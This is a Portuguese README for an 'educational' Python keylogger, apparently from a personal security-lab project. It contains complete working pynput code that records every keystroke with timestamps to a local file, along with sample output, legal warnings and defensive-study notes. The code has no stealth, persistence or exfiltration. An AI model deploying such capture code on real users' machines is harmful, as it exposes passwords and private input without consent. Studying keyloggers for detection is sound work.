# Keylogger Educativo em Python

## ⚠ Aviso legal e ético

Este projeto é um **keylogger educativo** para uso **exclusivo em laboratório pessoal**, com o objetivo de:

- Entender como funciona a captura de teclas.
- Estudar **defesa e detecção** (comportamento, logs, possível uso por atacantes).

É **proibido** usar este código para monitorar ou capturar dados de outras pessoas sem consentimento.  
Uso indevido pode ser crime, dependendo da legislação do seu país.

---

## Objetivo do projeto

Implementar um **keylogger local simples** em Python que:

- Captura teclas pressionadas (incluindo numpad).
- Registra cada evento com **data e hora**.
- Salva os registros em um arquivo de log com **timestamp no nome**.
- Permite finalizar a captura ao pressionar **ESC**.

**Não inclui**:

- Furtividade.
- Persistência.
- Envio de dados pela rede.
- Exfiltração de informações.

O foco é **aprendizado e defesa**, não uso ofensivo.

---

## Como funciona (visão geral)

O script:

1. Usa a biblioteca `pynput` para criar um **listener de teclado**.
2. Trata:
   - Teclas normais (`key.char`).
   - Números do numpad (via `key.vk`).
   - Teclas especiais (Enter, Shift, etc.).
3. Gera um arquivo de log com nome no formato:  
   `keylog_YYYY-MM-DD_HH-MM-SS.txt`
4. Para cada tecla pressionada:
   - Obtém o horário atual (`datetime.now()`).
   - Monta uma linha como:  
     `[2025-11-29 22:35:10] a`
   - Escreve no arquivo.
5. Encerra a captura quando a tecla **ESC** é liberada.

---

## Requisitos

- Python 3 instalado.
- Biblioteca `pynput`:

python -m pip install pynput

text

---

## Código principal

from datetime import datetime
from pynput import keyboard

Nome do arquivo com data e hora de início da captura
LOG_FILE = datetime.now().strftime("keylog_%Y-%m-%d_%H-%M-%S.txt")

def write_to_file(text):
with open(LOG_FILE, "a", encoding="utf-8") as f:
f.write(text)

def on_press(key):
key_str = None

text
# 1) Teclas com char normal (letras, números do topo, etc.)
try:
    if key.char is not None:
        key_str = key.char
except:
    pass

# 2) Numpad 0-9 via vk
if key_str is None and hasattr(key, "vk"):
    if 96 <= key.vk <= 105:  # Numpad 0-9
        key_str = str(key.vk - 96)
    else:
        key_str = f"[Key{key.vk}]"

# 3) Teclas especiais finais (Enter, Shift, etc.)
if key_str is None:
    key_str = f"[{key}]"

# 4) Timestamp em cada linha
timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
linha = f"[{timestamp}] {key_str}"

print(f"Tecla: {linha}")
write_to_file(linha + "\n")
def on_release(key):
if key == keyboard.Key.esc:
write_to_file("\n[ESC pressionado - encerrando]\n")
return False

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
listener.join()

text

---

## Exemplos de saída (prints)

> Ajuste os nomes das imagens conforme sua pasta real (ex.: `Prints/`).

### 1. Execução no terminal (exemplo textual)

Tecla: [2025-11-29 22:35:10] a
Tecla: [2025-11-29 22:35:11] 1
Tecla: [2025-11-29 22:35:12] 2
Tecla: [2025-11-29 22:35:13] [Key.space]
Tecla: [2025-11-29 22:35:14] 3
Tecla: [2025-11-29 22:35:20] [Key.esc]

text

### 2. Conteúdo do arquivo de log (exemplo textual)

[2025-11-29 22:35:10] a
[2025-11-29 22:35:11] 1
[2025-11-29 22:35:12] 2
[2025-11-29 22:35:13] [Key.space]
[2025-11-29 22:35:14] 3

[ESC pressionado - encerrando]

text

### 3. Prints em imagem (opcional)

Crie uma pasta, por exemplo `Prints/`, e coloque seus screenshots.  
Exemplo de referência no README:

3.1. Log local gerado
3.2. Visualização do arquivo de log
text

---

## Como usar (somente em ambiente próprio)

1. Salve o código em um arquivo, por exemplo: `keylogger_lab.py`.
2. Execute:

python keylogger_lab.py

text

3. Digite algumas teclas.
4. Pressione **ESC** para encerrar.
5. Abra o arquivo `keylog_YYYY-MM-DD_HH-MM-SS.txt` gerado.

---

## Uso para estudo de defesa

Este projeto pode ser usado para:

- Observar como um processo de captura de teclado se comporta no:
  - Gerenciador de Tarefas / Process Explorer.
  - Monitoramento de arquivos (arquivo de log crescendo).
- Pensar em:
  - Como um atacante poderia evoluir esse código (furtividade, exfiltração).
  - Que indicadores de comprometimento (IoCs) um blue team poderia monitorar.

**Não implemente** neste projeto:

- Envio automático de logs (e-mail, HTTP, etc.).
- Técnicas de ofuscação, persistência ou esconder o processo.

O foco é **aprendizado e defesa**, não uso ofensivo.